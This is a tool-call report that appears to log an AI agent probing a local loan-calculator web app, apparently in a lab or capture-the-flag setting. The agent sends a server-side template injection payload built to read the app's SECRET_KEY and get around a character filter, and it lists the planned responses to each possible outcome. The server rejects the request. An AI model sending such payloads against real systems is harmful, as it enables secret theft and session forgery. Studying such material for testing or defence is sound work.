# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: attr_test
- **Call ID**: 3JD3ypDCkTqEZLG6h94fpg0BIN4

## Parameters

Parameter generation took **11.12s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "attr_test",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(attr(config,'SECRET_KEY'))%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, if 'not a number' then attr() function works as dot-bypass (config value rendered but non-numeric); if 'forbidden characters' then attr keyword blocked; if 500 then sandbox error; if 200 with number then SECRET_KEY is numeric"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(attr(config,'SECRET_KEY'))%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (352 bytes):
GET /total_loan_payments?principal=%7B%25print%28attr%28config%2C%27SECRET_KEY%27%29%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 183ns, connect: 217.743µs, server: 4.295534ms, total: 5.142117ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 56)
[info] request packet [size:352] saved to /home/djx/yakit-projects/temp/http-request-2179009423.txt
[info] response packet [size:310] saved to /home/djx/yakit-projects/temp/http-response-3714851744.txt
[info] response packet (310 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 03:01:29 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.
``````````

## STDERR

(empty)
